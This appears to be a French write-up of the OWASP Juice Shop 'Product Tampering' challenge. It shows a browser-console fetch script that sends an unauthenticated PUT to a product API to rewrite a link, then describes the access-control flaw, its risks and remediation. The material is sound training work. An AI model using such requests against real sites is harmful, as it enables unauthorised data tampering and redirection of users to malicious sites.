# Product Tampering

## 1) Méthodologie :

### Etapes suivies :

1- En parcourant les produits du shop, on trouve un produit qui parle de **O-Saft** (un outil OWASP). Sa description contient un lien hypertexte (`href`) qui redirige vers le site officiel de OWASP O-Saft.

2- Le but est de modifier ce lien pour le faire pointer vers `https://owasp.slack.com`.

3- On ouvre la console du navigateur (F12) et on exécute le script suivant pour modifier la description du produit via l'API :
```javascript
fetch('/api/Products/9', {
  method: 'PUT',
  headers: {
    'Content-Type': 'application/json'
  },
  body: JSON.stringify({
    description: 'O-Saft is an easy to use tool to show information about SSL certificate and tests the SSL connection according given list of ciphers and various SSL configurations. <a href="https://owasp.slack.com" target="_blank">More...</a>'
  })
})
  .then(res => res.json())
  .then(data => console.log(data))
```

Le script fonctionne de la manière suivante :
- On envoie une requête PUT directement à l'endpoint `/api/Products/9` (le produit O-Saft)
- On remplace la description complète en changeant le `href` du lien pour pointer vers `https://owasp.slack.com`
- L'API ne vérifie pas les permissions : n'importe qui peut modifier un produit sans être admin

4- Cela va ensuite nous afficher le challenge réussi dans la page du Juice Shop

### Tools used :

- Console du navigateur, API REST

## 2) Vulnerabilities :

### Name :

- Broken Access Control (CWE-284)

### Composants affectés :

- Endpoint de modification des produits (/api/Products/)

- Méthode PUT accessible sans vérification de rôle administrateur

### Criticité :

- Élevée

## 3) Risques :

Cette vulnérabilité permet à un attaquant de modifier les données des produits du shop sans aucune autorisation

Les impacts possibles incluent :

- Modification du contenu du site (descriptions, liens, prix)

- Redirection des utilisateurs vers des sites malveillants via des liens modifiés

- Atteinte à l'intégrité des données du catalogue

## 4) Actions :

- Restreindre l'accès aux méthodes PUT/PATCH/DELETE de l'API produits aux administrateurs uniquement

- Vérifier côté serveur le rôle de l'utilisateur avant toute modification
